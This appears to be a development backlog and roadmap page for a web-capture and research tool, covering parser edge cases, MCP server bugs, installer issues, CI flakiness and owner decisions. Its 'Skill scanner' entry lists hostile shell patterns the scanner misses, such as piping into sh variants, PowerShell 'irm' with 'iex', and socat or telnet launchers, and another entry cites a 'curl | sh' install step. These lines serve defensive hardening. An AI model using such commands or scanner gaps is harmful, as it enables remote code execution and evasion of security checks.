- [ ] In scripts written without spaces a quote can cut a word (安全 inside 不安全); a Korean quote that drops a particle fails; `A » B » C [S1#B1]` breadcrumbs fail closed.
- [ ] `check` speed on hostile input: about 10 µs a byte through markdown-it (52.6 s for a crafted 5 MiB report). Ordinary prose costs about 1.7 times what it did.
- [ ] Fuzzy suggestions stop once the per-report work budget is spent on adversarial reports (documented in [docs/data-flow.md](data-flow.md)).
- [ ] Small escaped budgets (about 77 to 99 tokens) fail with `Token budget is too small for one evidence entry`; consider a higher `--max-tokens` minimum in escaped mode.

### Packs and output
- [ ] A3-7: INDEX.md "Read in order" sorts by relevance, so approved seeds (score 0) come last, and sources with no text are listed.
- [ ] `render.CONTROL_CHARACTERS` leaves out U+200E, U+200F and U+061C; the human output of `capture`, `collect` and `export` prints paths unescaped.
- [ ] Paging cache: no tests for threaded access or the 128 MiB bound in `paging.py`.

### MCP server
- [ ] Batches: `2025-03-26` is negotiated, which requires JSON-RPC batches, but every batch is refused with `-32600`. Process batches or stop negotiating that version. Fold into A3.
- [ ] Line limit: a line of exactly 8 MiB is accepted with `\n` but refused with `\r\n`.
- [ ] Error envelope: `details.param` versus the spec's `details.field`, `call_template` nesting, and no `call_template` on `INVALID_INPUT`. Decide and record in ADR 0003.
- [ ] `out` paths: `%USERPROFILE%\AppData\LocalLow` is not refused; `resume` can write into a pack inside a dot folder; `out: "~/runs/x"` is refused instead of expanding `~` or naming the accepted forms.
- [ ] `eatlas_job_status` is not implemented (W6.3).
- [ ] Frozen collect preview: `dry_run` returns a plan but does not store it; a real run takes its arguments again instead of a preview ID and an idempotency key.

### Profile: setup, doctor, uninstall
- [ ] POSIX restore with a no-replace move (`os.link` plus `unlink`) in `_Staging.restore`; planning still runs before the install lock.
- [ ] `UV_MISSING`'s `next_action` is still a `curl … | sh` command; change it to a link.
- [ ] `doctor` and `uninstall` recognise `<64 hex>.json` cache entries that nothing writes.
- [ ] A launcher whose bytes are unchanged keeps mode 0600 after upgrade, because `doctor` compares bytes only.
- [ ] `uninstall --yes` leaves `~/.claude/skills` and `~/.agents/skills` behind when setup created them; record created folders and remove them when empty.
- [ ] `run.ps1` finds only `eatlas.exe` on Windows, not `.cmd` or `.bat` shims.

### Skill scanner
- [ ] Not caught: `eval` followed only by literal words; ``eval echo `cat ./local` `` in prose; `| nice sh`, `| stdbuf sh`, `| busybox sh`; `$s = irm …; iex $s` split across statements; launchers using `socat`, `telnet` or `openssl s_client`; images checked only by their first bytes.

### Tests, CI and release
- [ ] Flaky: `test_m2_citations.py::test_c1_many_unclosed_comments_stay_linear` (5 s bound, 5.3 s on a CI runner). Make the bound relative.
- [ ] Flaky: `test_m2_collect.py::test_collect_resumes_after_termination_without_revisiting_finished_pages[first-followed]` counted one extra request once. Wait until no handler is active before the snapshot.
- [ ] Install smoke fails when the `--constraints` path has a space.
- [ ] CI artifact uploads after the determinism step lack `if: always()`.
- [ ] Limit the CI `push` trigger to `main` (closed by B1).
- [ ] Dependabot uv PRs update `uv.lock` but not `requirements-release.txt`; automate the re-export ([docs/dev/TODO.md](dev/TODO.md)).
- [ ] Remove the `exclude-newer-package` entry for `lxml-html-clean` in `pyproject.toml` after 2026-12-10, then re-lock.
- [ ] `uv` ignores the `<3.15` cap in `requires-python`; only pip enforces it.
- [ ] Plugin icon: `claude plugin validate .` warns `ICON_MISSING` (E6).
- [ ] Antigravity: `/eatlas-research …` was not tried in a real session.

## Decisions for the owner

- [ ] **H8:** two quotes that each contain one backtick fail closed, matching CommonMark. (a) Accept as resolved, or (b) add a hint to `check` output.
- [ ] **Branch protection on `main`:** make the `lint` job (and the Phase A gates) required checks, and block direct pushes. A direct push broke CI once.
- [ ] **ClawHub or Hermes skills hub publishing:** both are public. ClawHub requires MIT-0 while the skills say `license: MIT`.
- [ ] **Setup's shared folders:** keep writing both `~/.claude/skills` and `~/.agents/skills`? Every checked agent listed each skill once.
- [ ] **Curl-only installers:** run Grok Build, Kiro and Devin Desktop yourself to upgrade their rows.
- [ ] **Responsible-use note** for Beast mode (`docs/responsible-use.md`, with E1): safe by default; bot checks, logins and paywalls are the site's access control; Beast mode may conflict with a site's terms or local law and the user decides; robots.txt followed unless overridden for one site; no personal-data harvesting, paywall or login bypass, or overloading; not legal advice.
- [ ] **Security gate policy default** (Phase D): `flag` is proposed. `strict` would refuse packs from pages that merely discuss prompt injection.

## Skipped on purpose

| Idea | Why |
| --- | --- |
| Replace lxml/trafilatura or aiohttp with Scrapling | No speed gain (already lxml), would bypass the connect-time guard and risk anchors |
| Adaptive selectors in core | No per-site selectors here; similarity matching conflicts with exact-match trust |
| Scrapling spiders | `crawl.py` already does bounded, resumable, robots-aware crawling |
| Proxy rotation, residential proxies, TLS impersonation, fake Google referer | They hide who is asking; against the honest-fetch posture |
| CAPTCHA-solving services, saved logins or cookies | Bypass access controls; excluded in every mode |
| Embedding Scrapling MCP in `eatlas mcp` | Separate job; breaks "no network except capture and collect" |
| LLM or entailment judge in core | Breaks "no model calls"; offered as a hand-off (E5) |
| Local settings web page | Adds a server, a port and attack surface; the terminal menu and MCP question cover it |
| Web UI, hosted service, distributed workers now | New stack for little gain until single-machine limits hurt |
| A big-bang rewrite or a framework for Phase A | Small, behavior-preserving steps are safer and reviewable |

## Sources

**Owner's inputs (2026-12-09):** the upgrade plan and agent prompt for Beast mode and the P0–P2 tasks, and the dual-worker security reviewer prompt. Facts in them about Scrapling, MCP client support and the MCP spec are the owner's, not re-checked for this page; B3 and C2 re-check them before building.

**This repository:** [docs/todo.md](todo.md) and [docs/roadmap.md](roadmap.md) as of `f5eedd2` (their open items now live here), the [audit ledger](evidence/audit-ledger.md), [docs/audit/bug-hunt-2026-12.md](audit/bug-hunt-2026-12.md), the ADRs in [docs/adr/](adr/), and a read-only architecture review of `src/` for Phase A.

**Maintainability practice:**
- [Import Linter contract types](https://import-linter.readthedocs.io/en/stable/contract_types/independence/): layers, independence and forbidden contracts, checked with `lint-imports`.
- [Scientific Python development guide, style and static checks](https://learn.scientific-python.org/development/guides/style/): ruff, pre-commit or prek, and type checking configured in `pyproject.toml`.
- [Functional core, imperative shell](https://www.destroyallsoftware.com/screencasts/catalog/functional-core-imperative-shell): keep decisions in plain functions and I/O in a thin outer layer, which is the command layer and adapters in Phase A.
- John Ousterhout, *A Philosophy of Software Design*: deep modules with small interfaces. Michael Feathers, *Working Effectively with Legacy Code*: seams for changing behavior without editing callers.
